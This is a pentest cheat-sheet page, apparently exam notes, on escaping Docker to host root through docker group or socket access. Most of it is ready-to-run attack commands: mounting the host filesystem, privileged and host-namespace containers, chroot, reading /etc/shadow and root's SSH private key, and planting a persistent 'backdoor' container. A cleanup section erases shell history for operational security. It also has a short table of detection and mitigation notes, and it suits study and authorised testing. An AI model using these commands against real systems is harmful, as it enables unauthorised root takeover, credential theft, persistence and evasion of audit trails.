# Docker Container Escape
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** The current user is a member of the `docker` group or has read/write access to the Docker socket (`/var/run/docker.sock`).
>
> **FLOW:** VERIFY GROUP/SOCKET → MOUNT HOST FS OR RUN PRIVILEGED CONTAINER → `chroot` INTO HOST → ROOT ACCESS
>
> **PRIMARY CHECKS:** `id | grep docker`, `docker run -v /:/mnt`, `chroot /mnt`, `--privileged`
>
> **GOAL:** Bypass container isolation to gain immediate, unrestricted `root` access to the underlying host system.

---

## 🎯 OBJECTIVE

Exploit Docker group membership or socket access to break out of container isolation. Because the Docker daemon runs as `root`, any user who can communicate with it can instruct it to mount the host's root filesystem or run a privileged container, effectively granting full host `root` privileges without requiring a traditional kernel exploit.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Quick Docker Privilege Escalation Check
echo "[+] Docker group membership:"; id | grep docker
echo "[+] Docker service status:"; systemctl status docker 2>/dev/null
echo "[+] Available Docker images:"; docker images 2>/dev/null
echo "[+] Running containers:"; docker ps 2>/dev/null
echo "[+] Docker socket permissions:"; ls -la /var/run/docker.sock 2>/dev/null
```

## Manual

### Prerequisite Verification
```bash
# 1. Confirm group membership
id
# Expected output: uid=1000(user) gid=1000(user) groups=1000(user),999(docker)

# 2. Verify Docker daemon is running
docker --version
docker ps
```

> [!CHECK]  
> **Look for:**
> - The `docker` group in the `id` or `groups` output.
> - Read/write permissions (`crw-rw----`) on `/var/run/docker.sock` if not in the group.
> - Available lightweight images (e.g., `alpine`, `ubuntu`) to minimize download time during exploitation.

---

# 🧭 02 — DECISION TREE

```text
                     DOCKER ACCESS CONFIRMED
                          │
                          ▼
                 Check Available Images
                 (docker images)
                          │
                          ▼
                 Need to pull an image?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              docker pull     Proceed to Mount
              ubuntu/alpine         │
                    │               ▼
                    └─────► Run Container with Host Mount
                                (-v /:/mnt OR -v /:/hostfs)
                                      │
                                      ▼
                                Execute chroot /mnt
                                      │
                                      ▼
                                Verify Host Root Access
                                      │
                                      ▼
                                Post-Exploitation & Persistence
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Mount Host Filesystem

> [!WHEN]  
> You have Docker access and want the simplest, most reliable path to host root.

### EXPLOIT
```bash
# 1. Mount the host's root directory into the container at /mnt
docker run -v /:/mnt -it ubuntu bash

# 2. Inside the container, navigate to the mounted host filesystem
cd /mnt

# 3. Verify you are viewing the host's root directory
ls -la
# Expected: Should show host directories (bin, boot, etc, home, root, var), not container directories.
```

---

## Attack Vector 2 — Privileged Container Escape

> [!WHEN]  
> You need to interact with host devices, modify kernel parameters, or bypass standard mount restrictions.

### EXPLOIT
```bash
# 1. Run a privileged container with the host filesystem mounted
docker run --privileged -v /:/hostfs -it ubuntu bash

# 2. Change the root directory to the host filesystem
chroot /hostfs

# 3. Verify root context on the host
id
# Expected: uid=0(root) gid=0(root) groups=0(root)
```

---

## Attack Vector 3 — Full Namespace Breakout

> [!WHEN]  
> You need to interact directly with host processes, networks, or IPC without the overhead of `chroot`.

### EXPLOIT
```bash
# Run container sharing all host namespaces
docker run -it --pid=host --net=host --ipc=host --uts=host --privileged -v /:/host ubuntu bash

# Verify host process visibility
ps aux | grep systemd
# Expected: Should show host init/systemd processes, not just container processes.
```

---

# 🧪 04 — VERIFICATION

After escaping, confirm you are operating on the host system, not inside the container:

```bash
# 1. Check hostname (should match the host, not a random container ID)
hostname

# 2. Check cgroup (should show init/system scope, not docker scope)
cat /proc/1/cgroup

# 3. Verify access to host-sensitive files
cat /mnt/etc/shadow
cat /mnt/root/.ssh/id_rsa
```

> [!SUCCESS]  
> You have successfully broken out of the container and gained unrestricted `root` access to the underlying host operating system.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Docker escapes leave persistent artifacts (modified host files, running backdoor containers). Clean up to maintain operational security.

### Action
```bash
# 1. Remove any backdoor users or SSH keys added to the host
# (Execute from the chrooted host environment)
sed -i '/backdoor/d' /mnt/etc/passwd
rm -f /mnt/root/.ssh/authorized_keys

# 2. Remove persistent backdoor containers (if created)
docker rm -f backdoor

# 3. Clear bash history on the host
history -c
rm -f ~/.bash_history

# 4. Exit the container cleanly
exit
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
DOCKER ESCAPE WORKFLOW
│
├── 1. Verify: `id | grep docker` or `/var/run/docker.sock` access
├── 2. Acquire Image: `docker pull ubuntu` (if none available)
├── 3. Mount Host: `docker run -v /:/mnt -it ubuntu bash`
├── 4. Escape: `chroot /mnt`
├── 5. Verify: `cat /proc/1/cgroup` & `ls -la /`
└── 6. Exploit: Read `/etc/shadow`, add SSH key, or escalate further
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Check Docker Group | `id \| grep docker` |
| Check Socket Access | `ls -la /var/run/docker.sock` |
| List Images | `docker images` |
| Pull Image | `docker pull ubuntu` |
| Mount Host FS | `docker run -v /:/mnt -it ubuntu bash` |
| Privileged Escape | `docker run --privileged -v /:/hostfs -it ubuntu bash` |
| Chroot to Host | `chroot /hostfs` |
| Full Namespace Breakout | `docker run -it --pid=host --net=host --privileged -v /:/host ubuntu bash` |
| One-Liner Escape | `docker run -v /:/mnt -it ubuntu bash -c "cd /mnt/root && /bin/bash"` |
| Create Backdoor Container | `docker run -d --name backdoor -v /:/host --privileged ubuntu tail -f /dev/null` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Docker Group Abuse | Audit logs showing `docker run` commands executed by non-root users | **Never** add untrusted users to the `docker` group. Treat `docker` group membership as equivalent to `sudo` or `root`. |
| Socket Access | Unusual processes connecting to `/var/run/docker.sock` | Restrict socket permissions; use rootless Docker (`dockerd-rootless.sh`) for non-administrative users. |
| Privileged Containers | Auditd alerts on `docker run --privileged` or `--pid=host` | Implement OPA (Open Policy Agent) or Docker authorization plugins to block privileged container creation. |
| Host Mounting | Monitoring of `docker run -v /:/...` patterns | Enforce read-only mounts where possible; use AppArmor/SELinux profiles to restrict container capabilities. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Docker is not a security boundary.** The Docker daemon runs as `root`, and its API is designed to be fully trusted. If a user can communicate with that API (via group membership or socket access), they can instruct it to mount the host's `/` directory or disable all security features (`--privileged`). This is not a "vulnerability" in the traditional sense; it is the intended behavior of Docker. Therefore, `docker` group membership must be guarded as fiercely as the `root` password.

> [!TLDR]  
> **1. Check `docker` group → 2. `docker run -v /:/mnt -it ubuntu` → 3. `chroot /mnt` → 4. Host Root Achieved.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

